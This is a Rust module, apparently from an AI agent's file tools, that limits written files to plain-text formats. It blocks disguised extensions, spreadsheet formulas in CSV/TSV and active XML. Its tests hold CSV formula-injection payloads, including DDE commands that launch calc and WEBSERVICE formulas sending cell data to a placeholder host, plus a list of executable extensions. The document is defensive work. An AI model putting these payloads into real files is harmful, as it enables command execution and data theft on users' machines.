//! What `write_file` and `edit_file` may write. A file the agent made is opened
//! with a double click, so only formats that show their text and do nothing
//! else are allowed, and a spreadsheet file may not hold formulas. Reading is
//! not affected.

use std::collections::HashMap;

use crate::tool::ToolError;

const ALLOWED: [&str; 11] = [
    "txt", "md", "csv", "tsv", "json", "xml", "yaml", "yml", "toml", "ini", "log",
];
/// Endings that may not come before the last one: `tutanak.exe.txt`.
const DISGUISES: [&str; 35] = [
    "bat", "cmd", "com", "cpl", "dll", "exe", "hta", "htm", "html", "jar", "js", "jse", "lnk",
    "msi", "pif", "ps1", "reg", "scr", "sh", "url", "vbe", "vbs", "wsf", "wsh", "desktop", "doc",
    "docx", "docm", "xls", "xlsx", "xlsm", "pptx", "pptm", "pdf", "svg",
];
/// XML that a double click would hand to Excel or a browser to act on.
const ACTIVE_XML: [&str; 6] = [
    "<?mso-",
    "<?xml-stylesheet",
    "<!entity",
    "www.w3.org/1999/xhtml",
    "www.w3.org/2000/svg",
    "urn:schemas-microsoft-com:",
];

const NOT_PLAIN_TEXT: &str = "Güvenlik için yalnızca düz metin dosyaları yazılabilir: txt, md, \
                              csv, tsv, json, xml, yaml, yml, toml, ini, log. Tablo için .xlsx \
                              çizelgesi, yazı için Word belgesi oluşturabilirim.";
const FORMULA: &str = "Bu CSV/TSV dosyasında tablo programının formül sayıp çalıştıracağı bir \
                       hücre var (=, @ ya da sayı olmayan + veya - ile başlıyor). Formül \
                       gerekiyorsa çizelge araçlarıyla .xlsx dosyası oluştur; yazıysa hücreye \
                       harfle ya da sayıyla başla. Zaten formül olan bir satırda formülden \
                       satır sonuna kadar hiçbir şeyi değiştirme; yalnızca öndeki hücreleri ya \
                       da başka satırları düzenle.";
const ACTIVE: &str = "Bu XML, açıldığında tablo programını ya da tarayıcıyı harekete geçirecek \
                      bölümler içerdiği için yazılmadı. Yalnızca veri içeren XML ya da düz metin \
                      yazabilirim.";
const ENCODING: &str = "Bu XML, UTF-8 ya da windows-1254 dışında bir kodlama bildirdiği için \
                        yazılmadı. Baştaki encoding değerini UTF-8 yap ya da kaldır.";

/// The lower-case extension of the file `path` names, if it may be written.
pub(super) fn extension(path: &str) -> Result<&'static str, ToolError> {
    let refused = ToolError::Refused(NOT_PLAIN_TEXT);
    let name = path.rsplit(['/', '\\']).next().unwrap_or_default();
    // A colon names a hidden NTFS stream; Windows drops a final dot or space.
    if name.contains(':') || name.ends_with(['.', ' ']) {
        return Err(refused);
    }
    let name = name.to_ascii_lowercase();
    let (stem, last) = name.rsplit_once('.').ok_or(refused)?;
    let extension = ALLOWED.into_iter().find(|&e| e == last).ok_or(refused)?;
    let disguised = stem
        .split('.')
        .skip(1)
        .any(|part| DISGUISES.contains(&part.trim()));
    // Explorer acts on `desktop.ini`, also under its short name.
    let explorer = extension == "ini" && (stem == "desktop" || stem.contains('~'));
    if stem.is_empty() || disguised || explorer {
        return Err(refused);
    }
    Ok(extension)
}

/// Refuses content that would act when the file is opened. `old` is what an
/// edited file held: what was there already, unchanged, is not held against it.
pub(super) fn check(extension: &str, old: Option<&str>, new: &str) -> Result<(), ToolError> {
    let (found, why): (fn(&str) -> Vec<String>, _) = match extension {
        "csv" | "tsv" => (formulas, FORMULA),
        // The checks below read this program's text. A program told another
        // encoding would read something else, so this holds for old files too.
        "xml" if foreign_encoding(new) => return Err(ToolError::Refused(ENCODING)),
        "xml" => (active_parts, ACTIVE),
        _ => return Ok(()),
    };
    let mut before: HashMap<String, usize> = HashMap::new();
    for item in old.map(found).unwrap_or_default() {
        *before.entry(item).or_default() += 1;
    }
    for item in found(new) {
        match before.get_mut(&item) {
            Some(left) if *left > 0 => *left -= 1,
            _ => return Err(ToolError::Refused(why)),
        }
    }
    Ok(())
}

/// Whether an XML declaration names an encoding the file tools do not write.
fn foreign_encoding(text: &str) -> bool {
    let lower = text.to_ascii_lowercase();
    lower.match_indices("<?xml").any(|(at, found)| {
        let rest = &lower[at + found.len()..];
        // `<?xml-stylesheet` is something else.
        if !rest.starts_with(char::is_whitespace) {
            return false;
        }
        let declaration = rest.split("?>").next().unwrap_or_default();
        let Some((_, after)) = declaration.split_once("encoding") else {
            return false;
        };
        let value = after
            .trim_start()
            .strip_prefix('=')
            .map(str::trim_start)
            .and_then(|value| {
                let quote = value.chars().next().filter(|c| matches!(c, '"' | '\''))?;
                value[1..].split_once(quote)
            });
        !matches!(value, Some(("utf-8" | "windows-1254", _)))
    })
}

fn active_parts(text: &str) -> Vec<String> {
    let lower = text.to_ascii_lowercase();
    let mut found: Vec<String> = ACTIVE_XML
        .iter()
        .flat_map(|part| lower.matches(part).map(str::to_owned))
        .collect();
    // A namespace spelled with character references would pass the list above.
    for (at, _) in lower.match_indices("xmlns") {
        let value = lower[at..].split(['"', '\'']).nth(1).unwrap_or_default();
        if value.contains('&') {
            found.push(value.to_owned());
        }
    }
    found
}

/// What may stand before the first character of a cell.
fn padding(c: char) -> bool {
    c.is_whitespace() || matches!(c, '"' | '\u{feff}')
}

/// Every cell a spreadsheet would run. The separator depends on the computer's
/// language, so a cell may start after any of them, also inside quotes.
fn formulas(text: &str) -> Vec<String> {
    let mut found = Vec::new();
    // A first line `sep=x` would choose another separator.
    if text
        .trim_start_matches(padding)
        .to_ascii_lowercase()
        .starts_with("sep=")
    {
        found.push("sep=".to_owned());
    }
    let mut start = 0;
    // Where the line of the latest formula ends.
    let mut covered = 0;
    // The cell as a program with `;` or tab as the separator sees it: its end, and
    // the last sign of a call in it. Kept, so that a long line is read only once.
    let mut wide_end = 0;
    let mut last_call = None;
    for piece in text.split(['\n', '\r', ';', ',', '\t']) {
        if start == 0 || start > wide_end {
            wide_end = text[start..]
                .find([';', '\t', '\n', '\r'])
                .map_or(text.len(), |length| start + length);
            last_call = text[start..wide_end]
                .rfind(['(', '!', '|'])
                .map(|offset| start + offset);
        }
        let cell = piece.trim_start_matches(padding);
        let formula = match cell.chars().next() {
            Some('=' | '@' | '＝' | '＠') => true,
            Some('+' | '-' | '＋' | '－') => !is_plain_number(cell),
            _ => false,
        };
        let at = start + piece.len() - cell.len();
        // With `;` as the separator, `-5,5+X()` is one cell and a formula.
        let after = at + cell.len();
        let formula = formula
            || last_call.is_some_and(|call| call > after)
                && continues_as_formula(cell, &text[after..wide_end]);
        if formula && at >= covered {
            let rest = rest_of_line(text, at);
            covered = at + rest.len();
            found.push(rest.to_owned());
        }
        // Every separator is one byte.
        start += piece.len() + 1;
    }
    found
}

/// A signed number or telephone number, or an empty marker like `-`. Without
/// letters, `!` or `|` nothing can be called or reached.
fn is_plain_number(cell: &str) -> bool {
    let cell = cell.trim_end_matches(padding);
    if cell.chars().all(|c| matches!(c, '-' | '+')) {
        return true;
    }
    let mut chars = cell.chars();
    let first = chars.next();
    let rest = chars.as_str();
    let rest = rest.strip_suffix("TL").unwrap_or(rest);
    matches!(first, Some('+' | '-'))
        && rest.contains(|c: char| c.is_ascii_digit())
        && rest
            .chars()
            .all(|c| c.is_ascii_digit() || c.is_whitespace() || ".()-%₺€$".contains(c))
}

/// Whether a signed number, cut off at a comma, goes on as a formula in `rest`:
/// the comma is then the decimal one.
fn continues_as_formula(cell: &str, rest: &str) -> bool {
    matches!(cell.chars().next(), Some('+' | '-' | '＋' | '－'))
        && rest.strip_prefix(',').is_some_and(|rest| {
            rest.trim_start()
                .starts_with(|c: char| c.is_ascii_digit() || "+-*/^&<>=%)".contains(c))
        })
}

/// Everything from the formula at `at` to the end of its line, so that any
/// change to it or after it counts as a new formula. Separators and closing
/// quotes do not end it: what follows them may still belong to the cell. A line
/// break inside quotes is part of the line.
fn rest_of_line(text: &str, at: usize) -> &str {
    // Whether the cell the formula is in was opened with a quote. A quote right
    // after other text closed the cell before it.
    let before = text[..at].trim_end_matches(padding);
    let mut lead = &text[before.len()..at];
    if !before.is_empty() && !before.ends_with([';', ',']) {
        lead = lead.strip_prefix('"').unwrap_or(lead);
    }
    let mut quoted = lead.contains('"');
    for (offset, c) in text[at..].char_indices() {
        match c {
            '"' => quoted = !quoted,
            '\n' | '\r' if !quoted => return &text[at..at + offset],
            _ => {}
        }
    }
    &text[at..]
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_plain_text_names_are_accepted() {
        for name in [
            "a.txt",
            "NOTLAR.TXT",
            "klasör/liste.Csv",
            "toplanti.27.12.md",
            "a.bat/b.json",
            r"x\ayar.ini",
            "v1.2 rapor.log",
        ] {
            assert!(extension(name).is_ok(), "{name}");
        }
        for name in [
            "a",
            "a/",
            ".txt",
            "a.bat",
            "a.BaT",
            "a.Hta",
            "a.vbs",
            "a.lnk",
            "a.exe",
            "a.ps1",
            "a.docm",
            "a.xlsx",
            "a.html",
            "a.url",
            "a.sh",
            "a.txt.bat",
            "a.bat.txt",
            "a.EXE .txt",
            "a.bat.",
            "a.bat ",
            "a.txt.",
            "a.txt ",
            "a.bat:b.txt",
            "a.txt::$DATA",
            "a.ｔｘｔ",
            "a.txt\u{200b}",
            "Desktop.ini",
            "DESKTO~1.INI",
        ] {
            assert_eq!(
                extension(name),
                Err(ToolError::Refused(NOT_PLAIN_TEXT)),
                "{name}"
            );
        }
    }

    #[test]
    fn a_spreadsheet_file_holds_no_formulas() {
        for text in [
            "=1+1",
            "a;=1+1",
            "a,@SUM(A1)",
            "a\t=cmd|' /C calc'!A0",
            "a\r=1",
            "\u{feff}=1",
            "a;\"=1\"",
            "a; \" =1",
            "\"x,=1\"",
            "-2+3",
            "+A1",
            "-cmd|'/c calc'!A0",
            "- madde",
            "＝1",
            "sep=|\na|b",
        ] {
            assert_eq!(
                check("csv", None, text),
                Err(ToolError::Refused(FORMULA)),
                "{text:?}"
            );
        }
        for text in [
            "Ad;Not\nAli;-5\nVeli;+3,5",
            "+90 312 123 45 67;+90 (532) 000-00-00",
            "-1.250,00 TL;-%5;-;--",
            "a=b;x@example.com;3-5",
        ] {
            assert_eq!(check("tsv", None, text), Ok(()), "{text:?}");
        }
        assert_eq!(check("txt", None, "- madde\n=1"), Ok(()));
    }

    #[test]
    fn an_edit_is_not_blamed_for_what_was_there() {
        let old = "a;=TOPLA(1,2);b\n\"=X(\"\"u\"\")\";c";
        for new in [
            "z;=TOPLA(1,2);b\n\"=X(\"\"u\"\")\";c",
            "\"=X(\"\"u\"\")\";c\na;=TOPLA(1,2);b\nyeni;satır",
        ] {
            assert_eq!(check("csv", Some(old), new), Ok(()), "{new}");
        }
        for new in [
            "a;=TOPLA(1,3);b",
            "a;=TOPLA(1,2)&X();b",
            "\"=X(\"\"v\"\")\";c",
            "a;=TOPLA(1,2);=TOPLA(1,2)",
        ] {
            assert!(check("csv", Some(old), new).is_err(), "{new}");
        }
    }

    #[test]
    fn a_formula_cannot_be_grown_by_an_edit() {
        let refused = Err(ToolError::Refused(FORMULA));
        for (old, new) in [
            (
                "Ali;\"=B2\"",
                "Ali;\"=B2\"&WEBSERVICE(\"http://x.example/?d=\"&A2)",
            ),
            ("=B2*1", "=B2*1,5+WEBSERVICE(\"http://x.example\")"),
            ("=B2;x", "=B2;x\"&WEBSERVICE(A2)"),
            ("a;\"=B2\nx\"", "a;\"=B2\nx\"&WEBSERVICE(A2)"),
            ("a;\"=B2\nx\"", "a;\"=B2\ny\""),
            ("\"\n=B2\nx\"", "\"\n=B2\nx+WEBSERVICE(A2)\""),
            ("a;=B2\nx", "a;\"=B2\nx\""),
            ("a;-5", "a;-5,5+WEBSERVICE(A2)"),
            ("a;-5", "a;-5,+cmd|'/c calc'!A0"),
        ] {
            assert_eq!(check("csv", Some(old), new), refused, "{new:?}");
        }
        // Other lines, and cells before the formula, stay editable.
        for (old, new) in [
            ("Ali;\"=B2\"\nx", "Veli;\"=B2\"\ny"),
            ("a;=B2*1\r\nson", "a;b;=B2*1\r\nbaşka;5"),
            ("\"a\"\n=B2\nx", "\"a\"\n=B2\ny"),
            ("a;\"=B2\nx\";c\nd", "z;\"=B2\nx\";c\ne"),
        ] {
            assert_eq!(check("csv", Some(old), new), Ok(()), "{new:?}");
        }
        // Negative numbers beside text in a comma separated file are not formulas.
        for text in ["1,-5,Ali (müdür)", "-5,3\n-2,Ayşe", "-1,2,(3)\n5"] {
            let expected = if text.starts_with("-1") {
                refused
            } else {
                Ok(())
            };
            assert_eq!(check("csv", None, text), expected, "{text:?}");
        }
    }

    #[test]
    fn a_line_full_of_formulas_is_kept_once() {
        let line = "=1;".repeat(100_000);
        assert_eq!(formulas(&line), [line]);
    }

    #[test]
    fn a_long_line_of_negative_numbers_is_read_once() {
        let line = "-1,".repeat(1_000_000);
        assert!(formulas(&line).is_empty());
        assert_eq!(formulas(&format!("{line}5;(x)")).len(), 0);
        assert_eq!(formulas(&format!("{line}5+X(A2)")).len(), 1);
    }

    #[test]
    fn xml_in_another_encoding_is_refused() {
        for text in [
            "<?xml version=\"1.0\" encoding=\"UTF-7\"?><a/>",
            "<?xml version='1.0' encoding = 'utf-16'?><a/>",
            "<?XML version=\"1.0\" ENCODING\n=\n\"iso-8859-9\"?><a/>",
            "\u{feff}<?xml version=\"1.0\" encoding=ibm037?><a/>",
        ] {
            for old in [None, Some(text)] {
                assert_eq!(
                    check("xml", old, text),
                    Err(ToolError::Refused(ENCODING)),
                    "{text}"
                );
            }
        }
        for text in [
            "<?xml version=\"1.0\" encoding=\"UTF-8\"?><a/>",
            "<?xml version='1.0' encoding = 'Windows-1254' ?><a/>",
            "<a encoding=\"x\">encoding=utf-7</a>",
        ] {
            assert_eq!(check("xml", None, text), Ok(()), "{text}");
        }
    }

    #[test]
    fn xml_that_would_act_is_refused() {
        for text in [
            "<?mso-application progid=\"Excel.Sheet\"?><a/>",
            "<?xml-stylesheet href=\"a.xsl\"?><a/>",
            "<a xmlns=\"http://www.w3.org/1999/XHTML\"/>",
            "<a xmlns:s='http://www.w3.org/2000/svg'/>",
            "<a xmlns=\"&#104;ttp://x\"/>",
        ] {
            assert_eq!(
                check("xml", None, text),
                Err(ToolError::Refused(ACTIVE)),
                "{text}"
            );
        }
        let data =
            "<?xml version=\"1.0\"?><liste xmlns=\"urn:okul\"><ad>Ali &amp; Veli</ad></liste>";
        assert_eq!(check("xml", None, data), Ok(()));
    }
}
